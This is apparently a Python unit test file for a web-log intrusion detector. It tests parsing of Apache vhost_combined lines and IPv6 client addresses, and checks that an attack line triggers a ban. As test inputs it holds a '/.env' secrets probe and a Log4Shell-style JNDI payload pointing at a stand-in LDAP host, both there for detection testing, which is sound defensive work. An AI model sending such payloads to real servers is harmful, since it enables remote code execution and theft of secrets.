"""Registros web: formato vhost_combined de Apache y clientes detrás de un proxy (X-Forwarded-For)."""
from __future__ import annotations

import unittest
import unittest.mock as m

from helpers import Env
from sentinel import weblogs

FIN = '[01/Nov/2026:15:00:00 -0300] "GET /.env HTTP/1.1" 404 512 "-" "Mozilla/5.0"'


class VhostTests(unittest.TestCase):
    def test_vhost_combined_de_apache(self):
        for linea, ip in ((f"ejemplo.cl:443 203.0.113.9 - - {FIN}", "203.0.113.9"), (f"www.ejemplo.cl:80 2001:db8::7 - - {FIN}", "2001:db8::7"),
                          (f"[::1]:80 203.0.113.9 - - {FIN}", "203.0.113.9"), (f"203.0.113.9 - - {FIN}", "203.0.113.9")):
            r = weblogs.parse(linea)
            self.assertIsNotNone(r, linea); self.assertEqual(r["ip"], ip); self.assertEqual(r["path"], "/.env")

    def test_una_ipv6_al_principio_no_se_toma_por_vhost(self):
        self.assertEqual(weblogs.parse(f"2001:db8::1 - - {FIN}")["ip"], "2001:db8::1")
        self.assertEqual(weblogs.parse(f"fe80::1:80 - - {FIN}")["ip"], "fe80::1:80")

    def test_vhost_ataque_se_detecta(self):
        e = Env()
        try:
            baneadas = []
            banner = m.Mock(); banner.ban = lambda ip, why, *a, **k: baneadas.append(ip)
            w = weblogs.WebWatch(e.cfg, e.alerter, e.allow, banner)
            self.assertEqual(w.feed('ejemplo.cl:443 203.0.113.9 - - [01/Nov/2026:15:00:00 -0300] "GET /?x=${jndi:ldap://x/a} HTTP/1.1" 400 5 "-" "ua"'), ["web_rce"])
            self.assertEqual(baneadas, ["203.0.113.9"])
        finally:
            e.close()


if __name__ == "__main__":
    unittest.main()
